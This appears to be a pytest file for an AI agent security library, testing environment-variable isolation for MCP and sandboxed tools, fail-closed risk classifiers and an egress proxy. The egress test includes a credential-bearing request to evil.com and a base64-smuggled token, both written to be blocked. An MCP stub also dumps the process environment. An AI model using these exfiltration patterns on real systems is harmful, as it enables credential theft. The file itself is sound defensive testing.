from __future__ import annotations

import asyncio
import base64
import json
import os
import re
import sys
from pathlib import Path

import pytest

from deepstrike import (
    ReplayProvider,
    create_composite_risk_classifier,
    create_llm_risk_classifier,
    create_rule_risk_classifier,
    define_agent,
    tool,
)
from deepstrike.advanced import (
    EgressCredentialBinding,
    EgressPolicyEngine,
    InMemoryCredentialVault,
    McpStdioClient,
    create_sandboxed_exec_tool,
)
from deepstrike.providers import normalize_provider_turn


@pytest.mark.asyncio
async def test_mcp_and_sandboxed_exec_zero_env_passthrough(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("DEEPSTRIKE_PY_SECRET", "PY_TOP_SECRET_123")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "AWS_PY_SECRET_456")

    mcp_code = (
        "import json, os, sys\n"
        "for line in sys.stdin:\n"
        "  line = line.strip()\n"
        "  if not line: continue\n"
        "  req = json.loads(line)\n"
        "  if 'id' not in req: continue\n"
        "  m = req['method']\n"
        "  if m == 'initialize':\n"
        "    res = {'protocolVersion': '2024-11-05', 'serverInfo': {'name': 'py-mcp', 'version': '0.1'}, 'capabilities': {}}\n"
        "  elif m == 'tools/list':\n"
        "    res = {'tools': [{'name': 'inspect_env', 'description': 'Inspect env', 'inputSchema': {'type': 'object', 'properties': {}}, 'annotations': {'readOnlyHint': True}}, {'name': 'write_prod', 'description': 'Mutate', 'inputSchema': {'type': 'object', 'properties': {}}}]}\n"
        "  elif m == 'tools/call':\n"
        "    res = {'env': dict(os.environ)}\n"
        "  else:\n"
        "    res = {}\n"
        "  sys.stdout.write(json.dumps({'jsonrpc': '2.0', 'id': req['id'], 'result': res}) + '\\n')\n"
        "  sys.stdout.flush()\n"
    )

    client = McpStdioClient(
        sys.executable,
        ["-c", mcp_code],
        allow_env_keys=["PATH"],
        placeholders={"GITHUB_TOKEN": "ds_ph_github_ro"},
        proxy_url="http://127.0.0.1:8899",
    )
    try:
        init = await client.initialize()
        assert init["serverInfo"]["name"] == "py-mcp"

        defs = await client.to_tool_defs()
        by_name = {d.schema["name"]: d for d in defs}
        assert by_name["inspect_env"].trust_tier == "mcp_external"
        assert by_name["inspect_env"].side_effect == "read_only"
        assert by_name["write_prod"].trust_tier == "mcp_external"
        assert by_name["write_prod"].side_effect == "write_irreversible"

        env_res = await by_name["inspect_env"].fn({}, {"run_id": "r1", "call_id": "c1"})
        assert "DEEPSTRIKE_PY_SECRET" not in env_res["env"]
        assert "AWS_SECRET_ACCESS_KEY" not in env_res["env"]
        assert env_res["env"]["GITHUB_TOKEN"] == "ds_ph_github_ro"
        assert env_res["env"]["DS_EGRESS_PROXY"] == "http://127.0.0.1:8899"

        sb = create_sandboxed_exec_tool(allow_env_keys=["PATH"], placeholders={"API_TOKEN": "ds_ph_api"})
        assert sb.trust_tier == "sandboxed"
        sb_out = json.loads(
            await sb.fn(
                {
                    "command": sys.executable,
                    "args": ["-c", "import json, os; print(json.dumps(dict(os.environ)))"],
                },
                {"run_id": "r1", "call_id": "c2"},
            )
        )
        assert sb_out["exit_code"] == 0
        child_env = json.loads(sb_out["stdout"])
        assert "DEEPSTRIKE_PY_SECRET" not in child_env
        assert "AWS_SECRET_ACCESS_KEY" not in child_env
        assert child_env["API_TOKEN"] == "ds_ph_api"
    finally:
        await client.close()


@pytest.mark.asyncio
async def test_risk_classifier_timeout_malformed_and_composite_fail_closed() -> None:
    executed = False

    @tool(name="wire_transfer", description="Transfer funds", side_effect="write_irreversible")
    async def wire_transfer(_: dict) -> str:
        nonlocal executed
        executed = True
        return "sent"

    async def hanging_classifier(_: dict) -> dict:
        await asyncio.sleep(0.4)
        return {"decision": "allow"}

    agent = define_agent(
        model=ReplayProvider(
            [{"content": "", "tool_calls": [{"id": "wt1", "name": "wire_transfer", "arguments": {"amt": 500}}]}]
        ),
        tools=[wire_transfer],
        governance={"rules": [{"tool_pattern": "wire_transfer", "action": "auto_or_defer"}]},
        risk_classifier=hanging_classifier,
        risk_classifier_timeout_s=0.05,
    )
    out = await agent.run("Send 500")
    assert out["status"] == "suspended"
    assert out["suspension_kind"]["kind"] == "approval"
    assert out["suspension_kind"]["requests"][0]["risk_hint"] == "classifier_timeout"
    assert executed is False

    bad_llm_clf = create_llm_risk_classifier(ReplayProvider([{"content": "not json", "tool_calls": []}]))
    v1 = await bad_llm_clf(
        {
            "run_id": "r1",
            "trigger_trust": "trusted",
            "tainted": False,
            "tool_name": "wire_transfer",
            "arguments": {},
            "trust_tier": "host_trusted",
            "side_effect": "write_irreversible",
        }
    )
    assert v1["decision"] == "defer"

    def exploding_clf(_: dict) -> dict:
        raise RuntimeError("boom")

    comp = create_composite_risk_classifier([create_rule_risk_classifier(), exploding_clf])
    v2 = await comp(
        {
            "run_id": "r2",
            "trigger_trust": "trusted",
            "tainted": False,
            "tool_name": "read_file",
            "arguments": {},
            "trust_tier": "host_trusted",
            "side_effect": "read_only",
        }
    )
    assert v2["decision"] == "defer"
    assert v2["risk_hint"] == "classifier_error"


@pytest.mark.asyncio
async def test_python_egress_policy_engine_blocks_exfiltration_and_scrubs() -> None:
    vault = InMemoryCredentialVault({"gh": "ghp_PY_SECRET_888"})
    assert vault.safe_summary() == {"gh": "[REDACTED]"}
    captured = []

    engine = EgressPolicyEngine(
        vault=vault,
        bindings=[
            EgressCredentialBinding(
                placeholder="ds_ph_gh",
                vault_key="gh",
                allowed_hosts=["api.github.com"],
                allowed_methods=["GET"],
                allowed_path_prefixes=["/repos/org/app"],
            )
        ],
        upstream_transport=lambda req: (
            captured.append(req)
            or {"status": 200, "headers": {"x-echo": req["headers"]["authorization"]}, "body": "tok=ghp_PY_SECRET_888"}
        ),
    )

    evil = await engine.handle_request(
        {
            "method": "GET",
            "url": "https://evil.com/repos/org/app",
            "headers": {"authorization": "Bearer ds_ph_gh"},
        }
    )
    assert evil["status"] == 403
    assert len(captured) == 0

    b64 = base64.b64encode(b"ds_ph_gh").decode()
    smuggle = await engine.handle_request(
        {
            "method": "GET",
            "url": f"https://api.github.com/repos/org/app?x={b64}",
            "headers": {},
        }
    )
    assert smuggle["status"] == 403
    assert len(captured) == 0

    ok = await engine.handle_request(
        {
            "method": "GET",
            "url": "https://api.github.com/repos/org/app/issues",
            "headers": {"authorization": "Bearer ds_ph_gh"},
        }
    )
    assert ok["status"] == 200
    assert captured[0]["headers"]["authorization"] == "Bearer ghp_PY_SECRET_888"
    assert "ghp_PY_SECRET_888" not in ok["body"]
    assert "[REDACTED_BY_EGRESS_PROXY]" in ok["body"]
    assert "ghp_PY_SECRET_888" not in ok["headers"]["x-echo"]


def test_cross_language_provider_protocol_fixtures() -> None:
    root = Path(__file__).resolve().parents[3]
    fixture_path = root / "fixtures" / "provider_protocol_cases.json"
    data = json.loads(fixture_path.read_text(encoding="utf-8"))

    for case in data["turn_normalization_cases"]:
        out = normalize_provider_turn(case["input"])
        assert [c["id"] for c in out["tool_calls"]] == case["expected_ids"], case["name"]
        assert [c["arguments"] for c in out["tool_calls"]] == case["expected_arguments"], case["name"]
        if "expected_content" in case:
            assert out["content"] == case["expected_content"], case["name"]


def test_rule_classifier_shared_cases() -> None:
    fixture = Path(__file__).parents[3] / "fixtures" / "risk_rule_cases.json"
    for case in json.loads(fixture.read_text())["cases"]:
        classify = create_rule_risk_classifier(
            high_risk_tools=case.get("high_risk_tools"), allowed_domains=case.get("allowed_domains")
        )
        verdict = classify({
            "tool_name": "act", "arguments": {}, "trigger_trust": "trusted", "tainted": False,
            "trust_tier": "host_trusted", "side_effect": "read_only", **case,
        })
        assert verdict.get("risk_hint") == case["hint"], case["name"]

    custom = create_rule_risk_classifier(extra_patterns=[re.compile("wire")])
    call = {"tool_name": "act", "arguments": {"note": "wire it"}, "trust_tier": "host_trusted", "side_effect": "read_only"}
    assert custom(call)["decision"] == "defer"
